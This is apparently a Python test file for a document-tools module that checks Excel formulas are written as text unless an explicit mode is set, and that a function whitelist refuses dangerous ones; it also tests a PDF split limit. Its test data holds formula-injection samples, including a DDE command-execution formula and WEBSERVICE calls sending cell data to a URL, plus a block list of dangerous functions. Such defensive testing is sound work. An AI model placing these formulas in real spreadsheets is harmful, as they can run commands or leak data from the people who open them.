# SPDX-License-Identifier: Apache-2.0
# Copyright (c) 2026 Dmitry Moskvin (VBDUnit)
"""Формулы Excel в тулах документов (решение владельца 03.11): формула — только явным режимом `formulas=true` и по
белому списку функций в теле тула; без режима ячейка с «=» при создании книги — текст, правка — отказ текстом.
И предел частей `split_pdf` (право роли без `hidden=extract` — в `test_rights_stand`).

Разбор ячеек модуля сверяется с самой библиотекой: то, что модуль переписал в текст, библиотека формулой не считает.

> **Оснастка — не образец: тесты не образец, копировать код из tests/ в ядро и модули запрещено.**
"""
import importlib
import io
import unittest
import zipfile

from tests.stand.documents._support import PDF, XLSX, DocumentsStandCase

SAFE = ('=SUM(B2:B3)', '=IF(AND(A1>0,B1<5),ROUND(A1/B1,2),"нет")', '=_xlfn.XLOOKUP(A1,Лист2!A:A,Лист2!B:B)',
        "='Итоги 2026'!B2*2", '=IF(A1>0,"WEBSERVICE(x) HYPERLINK(y)","")', '=sum(a1:a3)', '=TODAY()-DATE(2026,1,1)')
DANGEROUS = {
    '=WEBSERVICE("https://x/?d="&A1)': 'WEBSERVICE',
    '=HYPERLINK("http://x","клик")': 'HYPERLINK',
    '=INDIRECT("A1")': 'INDIRECT',
    '=SUM(INDIRECT ("A"&B1))': 'INDIRECT',
    '=_xlfn.WEBSERVICE(A1)': 'WEBSERVICE',
    '=[1]Sheet1!A1': '[',
    "='C:\\docs\\[b.xlsx]S'!A1": 'C:',
    "=cmd|' /C calc'!A0": '|',
    '=SUM(http://x)': '://',
    '=INFO("directory")': 'INFO',
    '=IF(A1,"a)': 'quote',
}


def workbook(cell):
    return f'<workbook><sheet name="Л"><md>| a | b |\n|---|---|\n| 1 | {cell} |\n</md></sheet></workbook>'


def sheet_xml(data):
    book = zipfile.ZipFile(io.BytesIO(data))
    sheet = [name for name in book.namelist() if name.startswith('xl/worksheets/') and name.endswith('.xml')][0]
    shared = book.read('xl/sharedStrings.xml').decode() if 'xl/sharedStrings.xml' in book.namelist() else ''
    return book.read(sheet).decode(), shared


class FormulaRulesStand(DocumentsStandCase):
    """Правила модуля без пула: сканер функций и разбор ячеек таблиц книги (сверка с библиотекой)."""

    async def asyncSetUp(self):
        await super().asyncSetUp()
        self.rules = importlib.import_module('modules.documents.formulas')
        self.lib = importlib.import_module('modules.documents.lib.microooxml')

    def refusal(self, call, *arguments):
        with self.assertRaises(self.engine.Refusal) as caught:
            call(*arguments)
        return caught.exception

    def test_safe_formulas_pass_and_literals_are_data(self):
        for formula in SAFE:
            self.assertIsNone(self.rules.check(formula), formula)

    def test_dangerous_formulas_are_refused_with_the_name(self):
        for formula, name in DANGEROUS.items():
            refusal = self.refusal(self.rules.check, formula)
            shown = ' '.join(str(value) for value in refusal.values.values())
            if name == 'quote':
                self.assertEqual(refusal.key, 'formula_broken', formula)
            else:
                self.assertIn(name.casefold(), shown.casefold(), formula)

    def test_whitelist_is_conscious(self):
        for name in ('WEBSERVICE', 'FILTERXML', 'HYPERLINK', 'INDIRECT', 'OFFSET', 'INFO', 'CELL', 'CALL', 'REGISTER',
                     'EXEC', 'EVALUATE', 'RTD', 'IMAGE', 'LAMBDA', 'LET', 'DDE'):
            self.assertNotIn(name, self.rules.SAFE_FUNCTIONS, name)
        for name in ('SUM', 'AVERAGE', 'COUNTIFS', 'IFERROR', 'ROUNDUP', 'TEXT', 'DATE', 'VLOOKUP', 'XLOOKUP', 'INDEX',
                     'MATCH'):
            self.assertIn(name, self.rules.SAFE_FUNCTIONS, name)

    def seen_by_the_library(self, content):
        """Ячейки таблиц `<md>`, как их прочтёт библиотека при сборке книги: (формулы, прочие значения)."""
        budget = self.lib.Budget(self.lib.DEFAULT, None)
        formulas, others, stack = [], [], [self.lib.parse_tree(content, budget)]
        while stack:
            item = stack.pop()
            if item.kind != 'element':
                continue
            if item.tag == 'md':
                for row in self.lib.parse_md_element(item, budget).rows:
                    for cell in row:
                        if cell is not self.lib.MERGED:
                            (formulas if cell.kind == 'formula' else others).append(cell.value)
            stack.extend(item.children)
        return formulas, others

    def test_cells_become_text_exactly_as_the_library_reads_them(self):
        lines = ['| =SUM(A1) | \\=X | a\\|=b | \\^ | x |', '  =A1 | = | \x00=B |', '| \\ =C | \' =D | ^ | < | \\< |',
                 '=E', '| =F\\| | =G\\\\ |']
        content = ('<workbook><sheet name="S"><p a="<md>">t</p><!-- <md>| =H |</md> -->'
                   '<md at="A1">' + '\n'.join(lines) + '\n</md><blob>| =I |</blob></sheet></workbook>')
        before, kept = self.seen_by_the_library(content)
        self.assertEqual(sorted(before), sorted(['=SUM(A1)', '=X', '=A1', '=', '=B', '=C', '=E', '=F|', '=G\\']))
        made = self.rules.workbook(content, False)
        after, texts = self.seen_by_the_library(made)
        self.assertEqual(after, [])
        self.assertEqual(sorted(texts), sorted(kept + before), 'значения ячеек изменились')
        self.assertIn('<!-- <md>| =H |</md> -->', made)
        self.assertIn('<blob>| =I |</blob>', made)
        self.assertIn('<p a="<md>">t</p>', made)
        plain = content.replace('=', '+').replace('+"', '="')
        self.assertEqual(self.rules.workbook(plain, False), plain)

    def test_mode_checks_every_formula_cell(self):
        self.assertEqual(self.rules.workbook(workbook('=SUM(A1:A3)'), True), workbook('=SUM(A1:A3)'))
        refusal = self.refusal(self.rules.workbook, workbook('=WEBSERVICE(A1)'), True)
        self.assertEqual(refusal.values['name'], 'WEBSERVICE')
        self.assertEqual(self.refusal(self.rules.workbook, '<workbook><md>| =1 |', False).key, 'formula_markup')

    def test_edit_value(self):
        self.assertEqual(self.rules.cell_value(12, False), 12)
        self.assertEqual(self.rules.cell_value('текст', False), 'текст')
        self.assertEqual(self.refusal(self.rules.cell_value, '=SUM(A1)', False).key, 'formula_mode')
        self.assertEqual(self.rules.cell_value('=SUM(A1)', True), '=SUM(A1)')
        self.assertEqual(self.refusal(self.rules.cell_value, '=HYPERLINK("x")', True).key, 'formula_function')


class FormulaToolsStand(DocumentsStandCase):
    async def book(self, cell, **arguments):
        made = await self.answer('create_document', content=workbook(cell), format='xlsx', **arguments)
        self.assertEqual(made[0].type_hint, XLSX, getattr(made[0], 'text', None))
        return sheet_xml(await self.body(made[0]))

    async def test_without_mode_a_formula_is_written_as_text(self):
        sheet, shared = await self.book('=SUM(A1:A3)')
        self.assertNotIn('<f>', sheet)
        self.assertIn('=SUM(A1:A3)', shared)

    async def test_with_mode_a_safe_formula_is_a_formula(self):
        sheet, _shared = await self.book('=SUM(A1:A3)', formulas='true')
        self.assertIn('<f>SUM(A1:A3)</f>', sheet)
        sheet, _shared = await self.book('=IF(A1>0,"HYPERLINK(x)","")', formulas='true')
        self.assertIn('<f>', sheet)

    async def test_with_mode_a_dangerous_formula_is_refused(self):
        for cell, name in (('=WEBSERVICE("https://x/?d="&A1)', 'WEBSERVICE'), ('=HYPERLINK("http://x")', 'HYPERLINK'),
                           ('=INDIRECT("A1")', 'INDIRECT'), ('=[1]Sheet1!A1', '['),
                           ("='\\\\host\\share\\[b.xlsx]S'!A1", 'host')):
            answer = await self.answer('create_document', content=workbook(cell), format='xlsx', formulas='true')
            self.assertEqual(len(answer), 1, cell)
            self.assertFalse(hasattr(answer[0], 'try_read'), f'{cell}: книга собрана')
            self.assertIn(name, answer[0].text, cell)

    async def test_convert_to_xlsx_follows_the_same_rules(self):
        source = self.chunk(workbook('=WEBSERVICE(A1)').encode(), 'text/html', 'html')
        self.assertIn('WEBSERVICE', await self.text('convert_document', file_path=(source,), to='xlsx',
                                                    formulas='true'))
        made = await self.answer('convert_document', file_path=(source,), to='xlsx')
        sheet, shared = sheet_xml(await self.body(made[0]))
        self.assertNotIn('<f>', sheet)
        self.assertIn('=WEBSERVICE(A1)', shared)

    async def test_edit_cell_formula_needs_the_mode(self):
        refused = await self.text('edit_document', file_path=(self.xlsx(),), at='B2', content='=SUM(B1:B1)')
        self.assertIn('formulas=true', refused)
        made = await self.answer('edit_document', file_path=(self.xlsx(),), at='B2', content='=SUM(B1:B1)',
                                 formulas='true')
        book = [chunk for chunk in made if chunk.type_hint == XLSX][0]
        self.assertIn('<f>SUM(B1:B1)</f>', sheet_xml(await self.body(book))[0])
        refused = await self.text('edit_document', file_path=(self.xlsx(),), at='append',
                                  content='1;=WEBSERVICE("http://x")', formulas='true')
        self.assertIn('WEBSERVICE', refused)


class SplitLimitStand(DocumentsStandCase):
    async def test_split_over_the_limit_is_refused(self):
        from modules.documents import state
        limit = state.SETTINGS.pdf.split_max_parts
        one = await self.body(self.pdf('# Страница\n\nтекст'))
        many = self.chunk(self.engine.merge_pdf([(one, '')] * (limit + 1)), PDF, 'pdf')
        answer = await self.answer('split_pdf', file_path=(many,))
        self.assertEqual(len(answer), 1)
        self.assertFalse(hasattr(answer[0], 'try_read'))
        self.assertIn(str(limit + 1), answer[0].text)
        self.assertIn('pages', answer[0].text)
        self.assertIn(str(limit), await self.text('split_pdf', file_path=(many,), pages=';'.join(['1'] * (limit + 1))))
        parts = await self.answer('split_pdf', file_path=(many,), pages=f'1-{limit}; {limit + 1}')
        self.assertEqual([part.type_hint for part in parts], [PDF, PDF])


if __name__ == '__main__':
    unittest.main()
